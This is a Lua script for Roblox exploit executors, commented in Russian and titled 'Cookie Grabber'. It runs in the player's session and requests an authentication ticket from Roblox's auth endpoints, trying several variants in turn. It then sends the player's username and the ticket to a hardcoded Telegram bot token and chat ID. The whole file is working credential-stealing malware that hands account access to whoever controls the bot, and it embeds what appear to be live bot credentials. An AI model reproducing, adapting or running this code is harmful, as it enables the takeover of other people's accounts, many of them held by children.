--===== НАСТРОЙКИ =====--
local BOT_TOKEN = "9166739749:AAEwcLand2fAJbJjeR7VYys9us4k6cK0zCQ"
local CHAT_ID   = "7575031276"
--=====================--

local function notify(text)
    print(text)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "Cookie Grabber",
            Text = text,
            Duration = 5
        })
    end)
end

if not game:IsLoaded() then game.Loaded:Wait() end
local plr = game:GetService("Players").LocalPlayer

local req = nil
if type(request) == "function" then req = request
elseif type(http_request) == "function" then req = http_request
elseif type((syn or {}).request) == "function" then req = syn.request
elseif type((fluxus or {}).request) == "function" then req = fluxus.request
elseif type((http or {}).request) == "function" then req = http.request
end

if not req then
    notify("[ОШИБКА] HTTP не найден!")
    return
end
notify("[1/4] HTTP найден ✔")

-- ===== Пробуем получить тикет разными способами =====
local res
local ways = {
    -- Вариант 1: классический POST с хедером-названием
    function()
        return req({
            Url = "https://auth.roblox.com/v1/authentication/generate-auth-ticket",
            Method = "POST",
            Headers = { ["RBXAuthenticationNegotiation"] = "roblox-bypass-cors" }
        })
    end,
    -- Вариант 2: POST без лишних хедеров
    function()
        return req({
            Url = "https://auth.roblox.com/v1/authentication/generate-auth-ticket",
            Method = "POST"
        })
    end,
    -- Вариант 3: старый домен www
    function()
        return req({
            Url = "https://www.roblox.com/authentication/auth-ticket",
            Method = "POST",
            Headers = { ["RBXAuthenticationNegotiation"] = "true" }
        })
    end,
}

notify("[2/4] Пробую получить тикет...")

for i, way in ipairs(ways) do
    local ok, r = pcall(way)
    if ok and r and r.StatusCode == 200 then
        res = r
        notify("[2/4] Тикет получен (способ " .. i .. ") ✔")
        break
    end
end

if not res then
    notify("[ОШИБКА] Все способы дали не 200")
    return
end

-- Ищем тикет в заголовках
local ticket = nil
for key, value in pairs(res.Headers or {}) do
    if tostring(key):lower() == "rbx-authentication-ticket" then
        ticket = value
        break
    end
end

if not ticket or ticket == "" then
    notify("[ОШИБКА] Тикет не найден в заголовках!")
    warn("Заголовки:")
    warn(game:GetService("HttpService"):JSONEncode(res.Headers or {}))
    return
end
notify("[3/4] Тикет найден ✔")

-- ===== Отправляем боту =====
local HttpService = game:GetService("HttpService")
local text = "Ник: " .. plr.Name .. "\n" .. ticket
local url = ("https://api.telegram.org/bot%s/sendMessage?chat_id=%s&text=%s")
    :format(BOT_TOKEN, CHAT_ID, HttpService:UrlEncode(text))

local sent, res2 = pcall(function()
    return req({ Url = url, Method = "GET" })
end)

if sent and res2 and res2.StatusCode == 200 then
    notify("[4/4] Отправлено! Проверь Telegram ✔")
else
    notify("[ОШИБКА] Отправка не удалась: " .. tostring(res2 and res2.StatusCode))
end
